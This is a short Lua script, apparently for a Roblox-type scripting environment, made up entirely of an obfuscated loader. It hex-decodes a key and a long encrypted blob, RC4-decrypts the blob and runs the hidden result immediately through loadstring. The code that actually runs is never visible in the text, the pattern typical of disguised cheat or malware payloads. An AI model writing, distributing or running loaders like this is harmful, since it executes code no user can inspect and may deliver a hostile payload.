--[[ ⚓ El Capitan on top ]]
local k="e259680f5b45517055d995b36b11f22a99cd7813dcdaa52414c4e921857b6615"
local d="7c374ffc30677ef384ab6af1734d4bc9eac9b7fd5ef194edcddd40f23a4a6a6dda631e7115df21d991ceae78498effa89e2e41ce9c66bef147b6a51b5687d91fbc61777aaf45386bd32bfbba6f0deded99dd845d13dbf1c6bf3f30ed09d2b9d1b4343e2b1edb60f8ea3aa2247d5d2a0290582102e653137eefa43428f7c56ea13908f4b8702dc244ee66b4337d08d735681dde33f52415b8b1de29e9af407384b250bd669379b57df65a53b3f451207321cb9064fe957f66be24140fb032e8a71b65fd42875cfc37447f129942d2fc8e5c6535e12f648f154a8bb3b5b9b3d7e1f6daa774771198ea3e551f724d98ac5ca238083b6897a25f2546ee0573d76b9d98dc8df17f6837469bb64eb18563968a1f1565e7ca6b62add902b966d2ef3791354437c46d0167ac506eee5961ccc7f07680b46ebd658d481e87a6d9323fb43266cc36050670805806929954dec1c230d269b1fbb82caa0ebac99ad91ec978a7272b9bb02a37ae624ec200af6dfe0eaa3d38766abf197c34c041ace9cd3859336f575ba91bff7e733ca7f9ed8afd7953ccf1b64b873ce78cadf4e3fe382f62ccd7091faba8bc0d161bac4a1861084c7bc1a6c6c69fb5c3bd8b81f0d7ec0dd4c1292b22e0254370f7e1e99874fe075acf22ce37e0c9509372997a2736f6dd3313f060450af176d61b1ebb909ada28fd04550387720e99e26c1092ef72244b9695be89e39d42ff4ea93bef65567457bb2bf6c78e1aed0acb76402cc09f"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
